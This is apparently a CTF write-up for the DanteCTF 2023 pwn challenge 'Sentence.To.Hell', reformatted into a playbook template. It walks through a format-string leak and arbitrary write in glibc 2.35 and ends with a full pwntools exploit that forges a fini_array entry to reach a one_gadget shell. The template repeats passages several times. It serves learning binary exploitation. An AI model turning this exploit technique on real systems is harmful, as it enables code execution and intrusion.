# Sentence.To.Hell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-28FCB6DF8E3F2738`
> Repository: nobodyisnobody/write-ups
> Original path: DanteCTF.2023/pwn/Sentence.To.Hell/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DanteCTF.2023/pwn/Sentence.To.Hell/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** DanteCTF.2023
**Difficulty:** 

## Description

was a pwn challenge from DanteCTF 2023. I did not have time to participate to DanteCTF as I was doing justCTF instead... anyway I did this one quickly, which is a classic type of challenge where you can write a value to a chosen address to try to get code execution.

## Concept

was a pwn challenge from DanteCTF 2023. I did not have time to participate to DanteCTF as I was doing justCTF instead... anyway I did this one quickly, which is a classic type of challenge where you can write a value to a chosen address to try to get code execution.

## Objective

Reproduce the documented solution for Sentence.To.Hell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - The program
- 2 - Achieving code execution.
- 2 - Achieving code execution. (command 2)
- 2 - Achieving code execution. (command 3)

## Tools

python, pwntools, gdb, checksec, file

## Phases

### analysis: 1 - The program

the program is small , so the reverse is quick 😋, here is the main (and only) function: let's checksec the binary to see protection in place: Ok.. so, the author of the challenge gave us a format string vulnerability, the line printf(your_name) which will be useful to leak various addresses, like stack, libc, program base, etc... then we can choose an address and a value to write. and the program return. pretty classic. Useful to note: Here the library used is libc 2.35 (Ubuntu GLIBC 2.35-0ubunt

```c
int main(int argc, const char **argv, const char **envp)
{
  __int64 *target_addr; // [rsp+8h] [rbp-18h] BYREF
  __int64 value; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 canary; // [rsp+18h] [rbp-8h]

  canary = __readfsqword(0x28u);
  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  puts("Please, tell me your name: ");
  fgets(your_name, 12, stdin);
  your_name[strcspn(your_name, "\n")] = 0;
  printf("Hi, ");
  printf(your_name);        // format string vuln, used to 
  puts(" give me a soul you want to send to hell: ");
  __isoc99_scanf("%lu", &value);
  getchar();
  puts("and in which circle you want to put him/her: ");
  __isoc99_scanf("%lu", &target_addr);
  getchar();
  *target_addr = value;      // write choosen value to target address
  puts("Done, bye!");
  return 0;
}
```

**Expected:** return.

### analysis: 2 - Achieving code execution.

Well there are various way to achieve code execution, I found at least 3 different one, but maybe there are many more: 1. Leaking stack address with the format string vuln, and overwriting main return address on stack. 2. Leaking libc address with the format string vuln, and overwriting strlen libc GOT entry that will be called by puts() 3. leaking ld.so address with the format string vuln, and creating a fake fini_array table entry, that will be executed by _dl_fini called by run_exit_handlers(

```c
/* Is there a destructor function?  */
          if (l->l_info[DT_FINI_ARRAY] != NULL || (ELF_INITFINI && l->l_info[DT_FINI] != NULL))
            {
              /* When debugging print a message first.  */
              if (__builtin_expect (GLRO(dl_debug_mask) & DL_DEBUG_IMPCALLS, 0))
                _dl_debug_printf ("\ncalling fini: %s [%lu]\n\n", DSO_FILENAME (l->l_name), ns);

              /* First see whether an array is given.  */
              if (l->l_info[DT_FINI_ARRAY] != NULL)
              {
                ElfW(Addr) *array = (ElfW(Addr) *) (l->l_addr + l->l_info[DT_FINI_ARRAY]->d_un.d_ptr);
                unsigned int i = (l->l_info[DT_FINI_ARRAYSZ]->d_un.d_val / sizeof (ElfW(Addr)));
                while (i-- > 0)
                  ((fini_t) array[i]) ();
              }
```

**Expected:** return address on stack.

### analysis: 2 - Achieving code execution. (command 2)

Well there are various way to achieve code execution, I found at least 3 different one, but maybe there are many more: 1. Leaking stack address with the format string vuln, and overwriting main return address on stack. 2. Leaking libc address with the format string vuln, and overwriting strlen libc GOT entry that will be called by puts() 3. leaking ld.so address with the format string vuln, and creating a fake fini_array table entry, that will be executed by _dl_fini called by run_exit_handlers(

```c
ElfW(Addr) *array = (ElfW(Addr) *) (l->l_addr + l->l_info[DT_FINI_ARRAY]->d_un.d_ptr);
```

**Expected:** return address on stack.

### analysis: 2 - Achieving code execution. (command 3)

Well there are various way to achieve code execution, I found at least 3 different one, but maybe there are many more: 1. Leaking stack address with the format string vuln, and overwriting main return address on stack. 2. Leaking libc address with the format string vuln, and overwriting strlen libc GOT entry that will be called by puts() 3. leaking ld.so address with the format string vuln, and creating a fake fini_array table entry, that will be executed by _dl_fini called by run_exit_handlers(

```c
((fini_t) array[i]) ();
```

**Expected:** return address on stack.

### exploitation: 3 - The Exploit

you like to see fancy chars moving on screen? so it's finished, see you in the next world. *nobodyisnobody still learning..*

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./sentence_patched')
libc = ELF('./libc.so.6')

host, port = "challs.dantectf.it", "31531"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

# leak stack & libc address
sla('name: \n', '%p.%11$p.')
stack = int(rcu('Hi, ', '.'),16)
logleak('stack',stack)
libc.address = int(p.recvuntil('.',drop=True),16) - 0x29d90
logbase()
onegadgets = one_gadget('libc.so.6', libc.address)
# ret2main
target = stack+0x2148	# libcmain return address on stack
sla('hell: \n', str(libc.address+0x29d4c))
sla('her: \n', str(target))

# now we leak exe base & rltd_global address
target = stack+0x2148
sla('name: \n', '%13$p.%21$p')
exe.address = int(rcu('Hi, ', '.'),16)-0x1229
logleak('exe base',exe.address)
rtld = int(p.recvuntil(' ',drop=True),16)
logleak('rtld',rtld)
# ret2main again
sla('hell: \n', str(libc.address+0x29d4c))
sla('her: \n', str(target))

# write 
# makes l->l_info[DT_FINI_ARRAY] point to your_name variable on stack.. which will contains offset to a fake fini_array table (itself) which entry points to a onegadget
target = rtld+0x13b0
sla('name: \n', p64(onegadgets[8])+p16(0x4050)+b'\x00' )
sla('hell: \n', str(exe.address+0x4050))
sla('her: \n', str(target))

p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `DanteCTF.2023/pwn/Sentence.To.Hell/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DanteCTF.2023/pwn/Sentence.To.Hell/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
